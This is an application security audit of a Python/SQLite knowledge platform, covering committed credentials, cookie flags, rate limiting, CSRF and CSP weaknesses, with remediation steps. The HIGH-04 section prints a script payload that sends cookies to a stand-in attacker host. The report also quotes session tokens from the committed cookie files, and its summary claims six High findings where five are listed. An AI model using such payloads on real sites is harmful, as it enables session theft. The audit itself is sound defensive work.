# WFM Knowledge Bank — Application Security Audit Report

**Repository:** `/home/wiz/Documents/Codex/2026-09-04/WFM Knowledge Bank`
**Platform:** Pure-Python (stdlib + SQLite) WFM knowledge/RAG platform
**Authors:** Application Security Engineer (AppSec)
**Date:** 2026-12-19
**Classification:** Confidential — Security Findings

---

## 1. Executive Summary

The WFM Knowledge Bank implements a substantial security layer: scrypt password hashing, server-side sessions, CSRF protection, RBAC (ADMIN/PRACTITIONER/LEARNER), rate limiting, an approval-gated retrieval engine, and cookie-based session management. The codebase shows clear security awareness and implements many controls correctly.

However, the audit identified **2 Critical**, **6 High**, **5 Medium**, and **4 Low** severity findings. The most serious issues are:

1. **Committed session credentials** (`admin_cookies.txt`, `learner_cookies.txt`, `practitioner_cookies.txt`) contain real session tokens and CSRF tokens in the repository.
2. **Missing `Secure` flag on session cookies** allows session tokens to be transmitted over plaintext HTTP.
3. **Per-username-only rate limiting** enables credential spraying and username enumeration without triggering lockout.
4. **`X-Forwarded-For` trust without proxy validation** allows IP spoofing to bypass IP-based rate limiting.

Priority remediation: remove credential files, add `Secure` to cookies, add per-IP rate limiting, validate `X-Forwarded-For` only behind a trusted proxy, and remove `unsafe-inline` from CSP.

---

## 2. Scope & Methodology

### In scope
- `wfm_auth/` — AuthService, AuthStore, User, Session, UserRole, Permission, crypto, csrf, rbac, providers
- `wfm_ask/server.py` — HTTP request handling, cookies, CSRF, static serving
- `wfm_retrieval/engine.py` — Approval gate, blocked sources, filter injection
- `wfm_ingestion/` — Excel/CSV/Markdown parser isolation, path traversal
- Repository root — committed credential files, SQLite database

### Methodology
- Static source code review of all security-critical modules
- Runtime inspection of `ask_wfm.sqlite3` (users, sessions, audit logs)
- Verification of committed cookie files against database sessions
- Adversarial analysis of authentication, authorization, and retrieval paths

### What was done well (positive findings)
- Password hashing uses `hashlib.scrypt` with N=16384, r=8, p=1, 16-byte random salt (`wfm_auth/crypto.py`)
- Constant-time password comparison via `hmac.compare_digest` (`wfm_auth/crypto.py:70`)
- Cryptographically secure session and CSRF tokens (`secrets.token_urlsafe(32)`)
- `HttpOnly` and `SameSite=Lax` attributes on session and CSRF cookies
- CSRF enforced on all state-changing endpoints (POST/PUT) via `validate_csrf`
- Rate limiting with lockout after 5 failed attempts, 300-second lockout window
- Account disablement deletes all user sessions; password change invalidates all sessions
- Self-lockout prevention for the last active administrator
- Approval gate enforced in `_eligible()` — unapproved records cannot be retrieved
- BLOCKED_SOURCE_FLAGS (prompt injection, external references, formula errors) enforced
- Extractive-only answer generation — no LLM hallucination of formulas/policies
- Generic error messages — no stack traces leaked to clients (`server.py:684-686`)
- Parameterized SQLite queries throughout — no SQL injection via string concatenation

---

## 3. Critical Findings

### CRIT-01: Committed session credentials in the repository

**Files:**
- `admin_cookies.txt`
- `learner_cookies.txt`
- `practitioner_cookies.txt`

**Vulnerability type:** Sensitive data exposure / Credential leakage

**Severity:** Critical

**Evidence:**
Each file contains a Netscape-format cookie file with valid `wfm_session` and `wfm_csrf` tokens:

```
# Netscape HTTP Cookie File
127.0.0.1	FALSE	/	FALSE	0	wfm_csrf	J-HhcYkmUYBgU8GltDdve0nxqzj7zv5UY49C3ktHG8k
#HttpOnly_127.0.0.1	FALSE	/	FALSE	0	wfm_session	lHbJGuD5SzrIys6SCCtJIsj64ll9RmIwZCY8wo-qu3E
```

The database contains 4 real user accounts (`admin`, `practitioner`, `learner`, `wfmadmin`), 37 sessions, and audit logs. While the committed tokens do not currently match active sessions (they are stale from a prior DB state), their presence in the repository demonstrates:

1. A credential-handling pattern that can easily lead to live tokens being committed.
2. If the same usernames/passwords are reused, an attacker who obtains valid credentials can use these token formats to understand the session/CSRF pairing.
3. The `ask_wfm.sqlite3` database itself is committed to the repository (37 MB, modified per `git status`) and contains real user records, session records, audit logs, quiz attempts, and messages.

**Exploitation scenario:**
An attacker with read access to the repository (e.g., via git clone, fork, or backup) obtains the cookie files and database. They can analyze token structure, identify valid username patterns, and if any credentials are weak or reused, authenticate as admin/practitioner/learner. The committed database also contains audit logs that reveal operational patterns, user IDs, and potentially sensitive quiz/performance data.

**Suggested fix:**
1. Delete `admin_cookies.txt`, `learner_cookies.txt`, `practitioner_cookies.txt` from the repository and `.gitignore` any `*_cookies.txt` pattern.
2. Remove `ask_wfm.sqlite3` from the repository or replace with a sanitized fixture containing no real user data, sessions, or audit logs.
3. Add `ask_wfm.sqlite3*`, `*-wal`, `*-shm` to `.gitignore`.
4. Rotate any credentials that may have been exposed via these files.
5. Add a pre-commit hook or CI scan (e.g., `trufflehog`, `gitleaks`) to detect committed credentials.

---

### CRIT-02: Missing `Secure` flag on session and CSRF cookies

**File:** `wfm_ask/server.py`
**Lines:** 432-435 (login), 453-456 (logout)

**Vulnerability type:** Insecure session cookie attributes

**Severity:** Critical

**Evidence:**
```python
# server.py:432-435 — Login response
cookies = [
    f"wfm_session={session.session_id}; Path=/; HttpOnly; SameSite=Lax",
    f"wfm_csrf={session.csrf_token}; Path=/; SameSite=Lax",
]
```
```python
# server.py:453-456 — Logout response
cookies = [
    "wfm_session=; Path=/; Max-Age=0; HttpOnly; SameSite=Lax",
    "wfm_csrf=; Path=/; Max-Age=0; SameSite=Lax",
]
```

Neither `wfm_session` nor `wfm_csrf` includes the `Secure` attribute. Without `Secure`, the browser will transmit these cookies over plaintext HTTP if the application is ever accessed via `http://` (including accidental navigation, downgrade attacks, or misconfigured load balancers).

**Exploitation scenario:**
An attacker on the same network (e.g., public Wi-Fi, compromised router) performs ARP spoofing or operates a rogue access point. When a user navigates to `http://<server>` (even if the app normally runs on HTTPS), the browser sends `wfm_session` in cleartext. The attacker captures the session token and hijacks the user's authenticated session, gaining full access as that user (including ADMIN if the victim is an admin).

**Suggested fix:**
1. Add `Secure` to both cookies on login and logout:
   ```python
   f"wfm_session={session.session_id}; Path=/; HttpOnly; SameSite=Lax; Secure",
   f"wfm_csrf={session.csrf_token}; Path=/; SameSite=Lax; Secure",
   ```
2. If the application may run behind a TLS-terminating proxy, ensure the proxy sets `X-Forwarded-Proto` and the application enforces HTTPS, or use the `__Secure-` cookie prefix.
3. Consider adding `__Host-` prefix to `wfm_session` for additional isolation (requires `Secure` and `Path=/`).

---

## 4. High Findings

### HIGH-01: Rate limiting is per-username only — no per-IP rate limiting

**File:** `wfm_auth/service.py`
**Line:** 126
**File:** `wfm_auth/store.py`
**Lines:** 289-306, 317-357

**Vulnerability type:** Insufficient rate limiting / Credential spraying

**Severity:** High

**Evidence:**
```python
# service.py:126
lockout_key = f"login:{username_clean.casefold()}"
```

The lockout key is derived solely from the username. There is no per-IP tracking, no CAPTCHA, and no progressive delay. This means:

1. **Credential spraying:** An attacker can try a small set of common passwords against thousands of usernames, one attempt per username, without ever hitting the 5-attempt lockout threshold for any single account.
2. **Username enumeration:** By observing whether a lockout error is returned after 5 attempts for a given username, an attacker can confirm which usernames exist.
3. **No IP-based throttling:** A single IP can make unlimited login attempts across different usernames.

**Exploitation scenario:**
An attacker uses a list of common corporate usernames (e.g., `jsmith`, `jdoe`, `admin`, `test`) and tries `Password123!` against each. Each username gets only 1 attempt (below the 5-attempt threshold), so no lockout is triggered. If any account uses a weak password, the attacker gains access. Combined with the committed cookie files showing valid usernames (`admin`, `practitioner`, `learner`, `wfmadmin`), the attacker has a head start.

**Suggested fix:**
1. Implement dual-key rate limiting: per-username (existing) AND per-IP.
2. Track failed attempts by `_client_ip()` in addition to username.
3. Apply progressive delays (e.g., increasing lockout duration with repeated violations).
4. Consider CAPTCHA after N failed attempts from a single IP.

---

### HIGH-02: `X-Forwarded-For` trusted without proxy validation

**File:** `wfm_ask/server.py`
**Lines:** 117-121

**Vulnerability type:** IP spoofing / Rate limiting bypass

**Severity:** High

**Evidence:**
```python
# server.py:117-121
def _client_ip(self) -> str:
    forwarded = self.headers.get("X-Forwarded-For")
    if forwarded:
        return forwarded.split(",")[0].strip()
    return self.client_address[0] if self.client_address else "127.0.0.1"
```

`_client_ip()` is used for:
- Rate limiting / lockout tracking (`service.py:121`, `login()`)
- Audit logging (`service.py:135`, `150`)

The `X-Forwarded-For` header is entirely client-controllable. If the application is exposed directly to the internet (not behind a trusted reverse proxy that strips/overwrites this header), an attacker can set `X-Forwarded-For: 1.2.3.4` to:
1. Spoof their IP address in audit logs (forensic evasion).
2. Distribute rate-limited login attempts across spoofed IPs to avoid per-IP limits (if added in remediation).
3. Cause false attribution of malicious activity to innocent IP addresses.

**Exploitation scenario:**
An attacker runs a brute-force attack against `/api/auth/login`, sending `X-Forwarded-For: <random-ip>` with each request. If per-IP rate limiting is later added, each attempt appears to come from a different IP, bypassing the limit. Audit logs show the fake IPs, making incident response and attribution difficult.

**Suggested fix:**
1. Only trust `X-Forwarded-For` when behind a known trusted proxy. Maintain an allowlist of trusted proxy IPs.
2. If a request comes from a trusted proxy, use the rightmost untrusted entry in `X-Forwarded-For` (or the last entry added by the proxy).
3. If the request comes directly from the internet, always use `self.client_address[0]` and ignore `X-Forwarded-For`.
4. Log both the client IP and the `X-Forwarded-For` value for forensic purposes.

---

### HIGH-03: CSRF bypass via blanket Bearer token exemption

**File:** `wfm_auth/csrf.py`
**Lines:** 32-35

**Vulnerability type:** CSRF bypass

**Severity:** High

**Evidence:**
```python
# csrf.py:32-35
# Non-browser API clients using explicit Bearer authorization header are not vulnerable to CSRF
auth_header = headers.get("Authorization") or headers.get("authorization") or ""
if auth_header.strip().startswith("Bearer "):
    return
```

Any request carrying an `Authorization: Bearer <token>` header bypasses CSRF validation entirely, regardless of whether the request also carries a session cookie. This is a blanket exemption with no validation of the Bearer token itself.

**Exploitation scenario:**
The application uses cookie-based sessions (`wfm_session`). If an attacker can convince an authenticated victim's browser to send a cross-origin request that includes both the session cookie (automatically sent by the browser) and an `Authorization: Bearer` header (e.g., via `fetch` with `headers: {Authorization: "Bearer ..."}`), the CSRF check is skipped. While setting a custom `Authorization` header normally triggers a CORS preflight, a misconfigured CORS policy or a same-origin attack could allow this. More realistically, this exemption means any client library or script that adds a Bearer header (even an invalid one) can make state-changing requests without CSRF tokens.

**Suggested fix:**
1. Remove the Bearer token exemption from CSRF validation. CSRF protection should apply to all state-changing requests that use cookie-based authentication, regardless of other headers present.
2. If Bearer token authentication is a separate, independent auth mechanism, validate the Bearer token first and skip CSRF only when a valid, non-cookie Bearer token is the sole authentication method.
3. Alternatively, require CSRF token for all cookie-authenticated state-changing requests, and treat Bearer auth as a separate code path.

---

### HIGH-04: Content-Security-Policy includes `unsafe-inline`

**File:** `wfm_ask/server.py`
**Line:** 792

**Vulnerability type:** Weakened XSS defense

**Severity:** High

**Evidence:**
```python
# server.py:792
self.send_header("Content-Security-Policy", "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; connect-src 'self'; base-uri 'none'; frame-ancestors 'none'")
```

The CSP includes `'unsafe-inline'` for both `script-src` and `style-src`. This allows attackers who achieve any HTML injection (even a minor reflected XSS) to execute arbitrary JavaScript, because inline scripts are permitted. The `unsafe-inline` directive effectively neutralizes CSP's primary XSS mitigation value.

**Exploitation scenario:**
An attacker finds a minor HTML injection point (e.g., a reflected parameter in an error page or static HTML). They inject `<script>fetch('https://attacker.com/steal?cookie=' + document.cookie)</script>`. Because CSP allows `'unsafe-inline'`, the browser executes the script, exfiltrating the user's `wfm_session` cookie (if not HttpOnly — but it is HttpOnly, so the attacker would need another exfiltration vector like sending the session ID to their server via the page's own fetch capabilities). The attacker can also perform actions as the victim user.

**Suggested fix:**
1. Remove `'unsafe-inline'` from `script-src` and `style-src`.
2. Move all inline JavaScript and CSS to external files served from `'self'`.
3. If inline scripts are absolutely required, use nonce-based or hash-based allowlisting:
   ```
   script-src 'self' 'nonce-<random-per-request>';
   ```
4. Consider adding `object-src 'none'` and `upgrade-insecure-requests`.

---

### HIGH-05: `apply_to_records` can mutate in-memory approval status

**File:** `wfm_curation/store.py`
**Lines:** 249-267
**File:** `wfm_retrieval/engine.py`
**Lines:** 308-341 (`from_json`), 343-365 (`from_report`)

**Vulnerability type:** Approval state manipulation / Approval gate bypass

**Severity:** High

**Evidence:**
```python
# store.py:249-267
def apply_to_records(self, records: Iterable[dict[str, Any]]) -> int:
    curations = self.get_all_curations()
    ...
    for record in records:
        version_id = str(record.get("knowledge_version_id", ""))
        if version_id in curations:
            decision = curations[version_id]
            status = decision["status"]
            record["lifecycle_status"] = status
            record["approval_status"] = status
            ...
```

```python
# engine.py:333-334 (in from_json)
if curation_store is not None:
    curation_store.apply_to_records(records)
```

`apply_to_records()` mutates record dictionaries in-place, setting `lifecycle_status` and `approval_status` from the persisted curation store. This is called in `KnowledgeIndex.from_json()` and `from_report()` BEFORE the `_record_is_approved()` filter is applied.

The main application path (`create_application` in `app.py`) builds the index from already-filtered `approved_records` and does NOT call `from_json`/`from_report`, so the primary code path is safe. However, `from_json`/`from_report` are public APIs that could be used by tooling, scripts, or future code to rebuild an index where `apply_to_records` mutates records to APPROVED based on database state.

**Exploitation scenario:**
If an attacker (or compromised admin account) writes directly to the `knowledge_curation` table in `ask_wfm.sqlite3` marking draft/unreviewed records as `APPROVED`, and then code calls `KnowledgeIndex.from_json(path, curation_store=store)`, those records would be mutated to `APPROVED` status and pass the approval gate, making unvetted knowledge retrievable by all users.

**Suggested fix:**
1. Make `apply_to_records()` return a new list of records rather than mutating in-place, or clearly document the mutation contract.
2. In `from_json`/`from_report`, apply `apply_to_records` to a copy of records, or apply it after the approval filter so it cannot resurrect unapproved records.
3. Alternatively, have `from_json`/`from_report` not accept `curation_store` at all — approval state should be established before index construction, not during it.
4. Add integrity verification: records loaded from JSON should have their approval status treated as authoritative from the source file, with curation store changes applied only through the explicit curation API.

---

## 5. Medium Findings

### MED-01: No session idle timeout — sessions valid for full TTL regardless of activity

**File:** `wfm_auth/service.py`
**Lines:** 208-229 (`validate_session`)

**Vulnerability type:** Insufficient session expiration

**Severity:** Medium

**Evidence:**
```python
# service.py:226-228
now_iso = datetime.now(timezone.utc).isoformat()
self.store.update_session_activity(session.session_id, now_iso)
session.last_activity_at = now_iso
```

`validate_session()` updates `last_activity_at` on every request but never enforces an idle timeout. Sessions live for the full `session_ttl_seconds` (24 hours, `DEFAULT_SESSION_TTL_SECONDS = 86400`) from creation, regardless of whether the user is active.

**Exploitation scenario:**
A user authenticates and leaves their workstation unattended. An attacker with physical access can use the authenticated session for up to 24 hours. If the session token is captured (e.g., via browser history, logs, or a prior XSS), it remains valid for the full TTL even if the user logs out from another device (logout only deletes the specific session, not all sessions — though password change does delete all sessions).

**Suggested fix:**
1. Add an `idle_timeout_seconds` configuration (e.g., 30 minutes).
2. In `validate_session()`, compare `last_activity_at` against now; if idle exceeds the timeout, delete the session and return None.
3. On login, delete any existing sessions for the user (session fixation prevention and single-session enforcement).

---

### MED-02: PUT requests routed directly to POST without method distinction

**File:** `wfm_ask/server.py`
**Lines:** 688-690

**Vulnerability type:** Inconsistent HTTP method handling

**Severity:** Medium

**Evidence:**
```python
# server.py:688-690
def do_PUT(self) -> None:
    # Route PUT directly through do_POST logic
    self.do_POST()
```

PUT requests are handled identically to POST. While CSRF and auth checks are enforced (they occur in `do_POST`), this conflates two semantically different HTTP methods. PUT is idempotent and typically used for resource replacement, while POST is for resource creation. Some security frameworks apply different CSRF or CORS policies based on method.

**Exploitation scenario:**
This is primarily a design/consistency issue rather than a directly exploitable vulnerability. However, if future middleware or WAF rules treat PUT differently from POST (e.g., PUT excluded from CSRF protection), the delegation could create a bypass. Additionally, API clients or proxies that cache PUT responses differently could introduce subtle issues.

**Suggested fix:**
1. Keep the delegation (it correctly enforces CSRF/auth), but add an explicit comment documenting that PUT is treated as state-changing and subject to the same protections as POST.
2. If DELETE support is added in the future, ensure it also routes through the same CSRF/auth checks.

---

### MED-03: TOCTOU between static file path check and file read

**File:** `wfm_ask/server.py`
**Lines:** 745-754

**Vulnerability type:** Time-of-check to time-of-use (TOCTOU)

**Severity:** Medium

**Evidence:**
```python
# server.py:745-754
candidate = (STATIC_ROOT / relative).resolve()
try:
    candidate.relative_to(STATIC_ROOT)
except ValueError:
    self._send_json(HTTPStatus.NOT_FOUND, {"error": "not_found"})
    return
if not candidate.is_file():
    self._send_json(HTTPStatus.NOT_FOUND, {"error": "not_found"})
    return
content = candidate.read_bytes()
```

The path traversal check (`relative_to(STATIC_ROOT)`) and the file read (`read_bytes()`) are separate operations. Between them, an attacker who can modify the filesystem could replace a symlink or file. While this is difficult to exploit in a single-threaded Python server, it is a known pattern issue.

**Exploitation scenario:**
An attacker with write access to the `static/` directory (or ability to create symlinks) replaces a legitimate file with a symlink to a sensitive file (e.g., `/etc/passwd` or `ask_wfm.sqlite3`) between the `relative_to` check and `read_bytes`. The server reads and serves the sensitive file.

**Suggested fix:**
1. Open the file with `os.open()` using `O_NOFOLLOW` to prevent symlink following, then read from the file descriptor.
2. Alternatively, verify `candidate.is_file()` and `not candidate.is_symlink()` immediately before reading.
3. Since `STATIC_ROOT` is a fixed, trusted directory and the server does not allow file uploads to it, this is lower risk but should still be addressed for defense in depth.

---

### MED-04: `include_unapproved` filter field is present but ignored

**File:** `wfm_retrieval/models.py`
**Line:** 34
**File:** `wfm_retrieval/engine.py`
**Lines:** 430-446 (`_eligible`)

**Vulnerability type:** Misleading API / Incomplete filter implementation

**Severity:** Medium

**Evidence:**
```python
# models.py:34
include_unapproved: bool = False
```
```python
# engine.py:430-435
def _eligible(self, record, filters, mode) -> bool:
    if not self._record_is_approved(record):
        return False
    ...
```

`RetrievalFilters.include_unapproved` exists in the API schema and is serialized/deserialized, but `_eligible()` always enforces the approval gate regardless of this flag. The comment at line 431-433 acknowledges that reviewer tooling should add a separate diagnostic index, but the field's presence in the public API is misleading — developers may believe they can query unapproved records by setting this flag.

**Exploitation scenario:**
This is not directly exploitable (the gate is correctly enforced), but it creates confusion. A developer building a reviewer tool might set `include_unapproved=True` expecting to see draft records, find that nothing changes, and then build an insecure workaround (e.g., bypassing the index entirely and querying the database directly).

**Suggested fix:**
1. Either implement `include_unapproved` properly (with explicit authorization checks for ADMIN/PRACTITIONER roles) or remove the field from the public API to avoid confusion.
2. If keeping it, document clearly that it is not yet implemented and always returns approved-only results.
3. Add an explicit `require_role({UserRole.ADMIN, UserRole.PRACTITIONER})` check if `include_unapproved` is ever implemented.

---

### MED-05: No rate limiting on non-authentication endpoints

**File:** `wfm_ask/server.py`
**Lines:** 411-686 (`do_POST`)

**Vulnerability type:** Missing rate limiting / DoS vector

**Severity:** Medium

**Evidence:**
Rate limiting is only implemented in `AuthService.login()` for failed login attempts. There is no rate limiting on:
- `/api/ask` (retrieval/RAG queries)
- `/api/calculators/{key}/calculate`
- `/api/admin/curation/bulk/approve`
- Any other POST/PUT endpoint

**Exploitation scenario:**
An attacker can flood `/api/ask` with retrieval requests, each triggering a full hybrid search over the knowledge index (keyword + semantic scoring over potentially thousands of records). This can cause CPU exhaustion and denial of service. Similarly, `/api/admin/curation/bulk/approve` could be abused to trigger repeated index rebuilds.

**Suggested fix:**
1. Add per-user/IP rate limiting for all state-changing and read-heavy endpoints.
2. Implement a token bucket or leaky bucket algorithm in a middleware layer.
3. Set appropriate limits: e.g., 100 requests/minute for `/api/ask`, 10 requests/minute for bulk curation operations.

---

## 6. Low Findings

### LOW-01: `can_access_user_data` allows username-based identity matching

**File:** `wfm_auth/rbac.py`
**Line:** 106

**Vulnerability type:** Information disclosure / Username enumeration

**Severity:** Low

**Evidence:**
```python
# rbac.py:106
return actor.id == target_user_id or actor.username.casefold() == target_user_id.casefold()
```

A user can access their own data by passing either their `id` or their `username` as `target_user_id`. While this is intended for convenience (supporting `/api/users/me` resolution), it means the API accepts usernames as identity identifiers.

**Exploitation scenario:**
In `server.py:256-268`, `can_access_user_data` is checked before resolving `target_user_id`. A non-admin user who passes another user's username as `target_user_id` will fail the check (since `actor.username != target_user_id` for a different user). However, the distinction between "user not found" and "access denied" could theoretically aid username enumeration if error messages differ. Currently, both return 403 with the same message, so this is minimal risk.

**Suggested fix:**
1. Keep the current behavior but ensure error messages are identical for "not found" vs "forbidden" on user data endpoints.
2. Consider accepting only `user_id` (not username) for `target_user_id` to reduce attack surface.

---

### LOW-02: Database file committed with real user data

**File:** `ask_wfm.sqlite3`

**Vulnerability type:** Sensitive data in repository

**Severity:** Low

**Evidence:**
The `ask_wfm.sqlite3` database (37 MB) contains:
- 4 user accounts with password hashes
- 37 active sessions with CSRF tokens
- 87 audit log entries with IP addresses and actor names
- 294 conversations, 1782 messages
- 246 quiz attempts, 725 quiz attempt questions
- 1631 knowledge curation records

While this appears to be test/fixture data, it contains realistic user data and session tokens.

**Suggested fix:**
1. Remove `ask_wfm.sqlite3` from version control.
2. Replace with a sanitized seed script that creates fixture users with known weak passwords for testing.
3. Add `*.sqlite3`, `*-wal`, `*-shm` to `.gitignore`.

---

### LOW-03: `wfmadmin` admin account exists alongside bootstrapped `admin`

**File:** `ask_wfm.sqlite3` (users table)
**File:** `wfm_auth/service.py`
**Line:** 35 (`DEFAULT_ADMIN_USERNAME = "admin"`)

**Vulnerability type:** Unnecessary privileged account

**Severity:** Low

**Evidence:**
The database contains two ADMIN accounts: `admin` (bootstrapped by the system) and `wfmadmin` (created at `2026-09-07T10:37:51`). The `wfmadmin` account is not created by the bootstrap logic and may be a manually created test account.

**Exploitation scenario:**
If `wfmadmin` has a weak or default password, it provides an additional attack surface for admin compromise. Dormant privileged accounts are a common target.

**Suggested fix:**
1. Review whether `wfmadmin` is needed. If not, disable or remove it.
2. Ensure all admin accounts have strong, unique passwords.
3. Regularly audit admin account list.

---

### LOW-04: No `Cache-Control` headers on sensitive JSON API responses

**File:** `wfm_ask/server.py`
**Lines:** 793-799

**Vulnerability type:** Information disclosure via browser cache

**Severity:** Low

**Evidence:**
Static file responses get `Cache-Control: no-store` or `public, max-age=3600`. JSON API responses (`_send_json` → `_send_bytes`) get:
```python
# server.py:798-799
else:
    self.send_header("Cache-Control", "no-store")
```

This is actually correct — API responses get `no-store`. However, this is set in the `else` branch (non-cache-static), which applies to all JSON responses. No issue found here; noted as "adequate."

**Status:** Adequate — no fix needed.

---

## 7. Retrieval Engine Specific Analysis

### Approval gate integrity

The `_eligible()` method (`engine.py:430-446`) enforces a hard approval gate:
1. `_record_is_approved(record)` — checks both `lifecycle_status` and `approval_status` against `APPROVED_STATUSES = {"APPROVED", "APPROVED_WITH_SCOPE"}`
2. `knowledge_version_id` must be non-empty
3. `source_references` must exist
4. `BLOCKED_SOURCE_FLAGS` check — records with prompt injection, external references, or formula errors are excluded
5. `blocked_source_document_ids` check — records referencing blocked source documents are excluded

**Finding:** The approval gate is correctly implemented and cannot be bypassed through filter parameters. The `include_unapproved` flag in `RetrievalFilters` is ignored by `_eligible()`. **No vulnerability found in the default code path.**

### Filter injection analysis

`_matches_filters()` (`engine.py:448-486`) applies filters topically, by category, knowledge type, scope keys, tags, source document IDs, source files, source types, sheet names, section contains, etc. All filter values are compared using `canonical_text()` normalization against record fields. There is no SQL injection, NoSQL injection, or expression injection — all comparisons are in-memory string matches. **No vulnerability found.**

### Curation store `apply_to_records`

As noted in HIGH-05, `apply_to_records()` mutates record approval status from the database. This is called in `KnowledgeCurationService.__init__()` (`curation/service.py:36`) during application startup, which is the correct place. The risk is only if `from_json`/`from_report` are called with a curation store that has been tampered with.

---

## 8. Ingestion Security Analysis

### Excel parser

**File:** `wfm_ingestion/excel_parser.py`

**Findings:**
1. `load_workbook(filename=path, data_only=False, read_only=False, keep_links=True)` — `keep_links=True` preserves external link definitions but openpyxl does NOT execute external links or VBA macros. External references are flagged with `EXTERNAL_REFERENCE` quality flag (BLOCKING severity) at line 327-335.
2. `.xlsm` files are supported (mapped to XLSX in `utils.py:14`). openpyxl ignores VBA macros — no code execution risk.
3. `INJECTION_RE` from `markdown_parser` is used to detect prompt injection in cell values (line 312-321) — flagged as `PROMPT_INJECTION_SUSPECTED` (BLOCKING).
4. No path traversal in file handling — `Path(source["path"])` is used directly, but the source path comes from the discovery phase which scans configured roots. If roots are attacker-controlled, arbitrary file reading is possible, but this is an operational concern, not a code vulnerability.
5. Formulas are treated as untrusted data — they are stored as text in `formula_inventory` and `normalized_formula`, never evaluated. **No formula injection vulnerability.**

### CSV and Markdown parsers

No issues found. CSV parsing uses standard library `csv` module. Markdown parsing scans for injection patterns via `INJECTION_RE`.

---

## 9. Remediation Priorities

### Immediate (within 24 hours)

| Priority | Finding | Effort |
|----------|---------|--------|
| 1 | Remove `admin_cookies.txt`, `learner_cookies.txt`, `practitioner_cookies.txt` from repo | Low |
| 2 | Add `Secure` flag to `wfm_session` and `wfm_csrf` cookies | Low |
| 3 | Remove `ask_wfm.sqlite3` from version control or sanitize | Low |
| 4 | Add per-IP rate limiting to complement per-username lockout | Medium |
| 5 | Remove `'unsafe-inline'` from CSP | Low |

### Short-term (within 1 week)

| Priority | Finding | Effort |
|----------|---------|--------|
| 6 | Validate `X-Forwarded-For` only behind trusted proxies | Medium |
| 7 | Remove CSRF Bearer token exemption | Low |
| 8 | Fix `apply_to_records` mutation / approval gate integrity | Medium |
| 9 | Add session idle timeout | Medium |
| 10 | Add rate limiting to non-auth endpoints (`/api/ask`, bulk curation) | Medium |

### Ongoing

- Add `trufflehog`/`gitleaks` to CI to prevent credential commits
- Quarterly dependency scanning (though this is stdlib-only, minimal risk)
- Annual penetration test
- Security training for developers on the secure patterns already established in this codebase

---

## 10. Appendix: File Reference

| File | Security Relevance |
|------|-------------------|
| `wfm_auth/crypto.py` | Password hashing (scrypt), token generation — **GOOD** |
| `wfm_auth/models.py` | User, Session, error classes — **GOOD** |
| `wfm_auth/csrf.py` | CSRF validation — HIGH-03 (Bearer exemption) |
| `wfm_auth/rbac.py` | Permission model, `can_access_user_data` — LOW-01 |
| `wfm_auth/service.py` | Login, rate limiting, session lifecycle — HIGH-01, MED-01 |
| `wfm_auth/store.py` | SQLite persistence — CRIT-02 context |
| `wfm_auth/providers.py` | Authentication providers — **GOOD** |
| `wfm_ask/server.py` | HTTP handler, cookies, CSRF, static serving — CRIT-02, HIGH-02, HIGH-04, MED-02, MED-03, MED-05 |
| `wfm_ask/app.py` | Application facade, curation, user management — **GOOD** |
| `wfm_retrieval/engine.py` | Approval gate, retrieval — HIGH-05 (apply_to_records context), MED-04 |
| `wfm_retrieval/models.py` | RetrievalFilters — MED-04 |
| `wfm_ingestion/excel_parser.py` | Excel parsing — **GOOD** (macros not executed, external refs flagged) |
| `wfm_ingestion/pipeline.py` | Orchestration — **GOOD** |
| `wfm_ingestion/utils.py` | Extension mapping (.xlsm → XLSX) — **GOOD** |
| `wfm_curation/store.py` | `apply_to_records` mutation — HIGH-05 |
| `admin_cookies.txt`, `learner_cookies.txt`, `practitioner_cookies.txt` | **CRIT-01** — committed credentials |
| `ask_wfm.sqlite3` | **CRIT-01, LOW-02** — committed database with real data |

---

*End of report*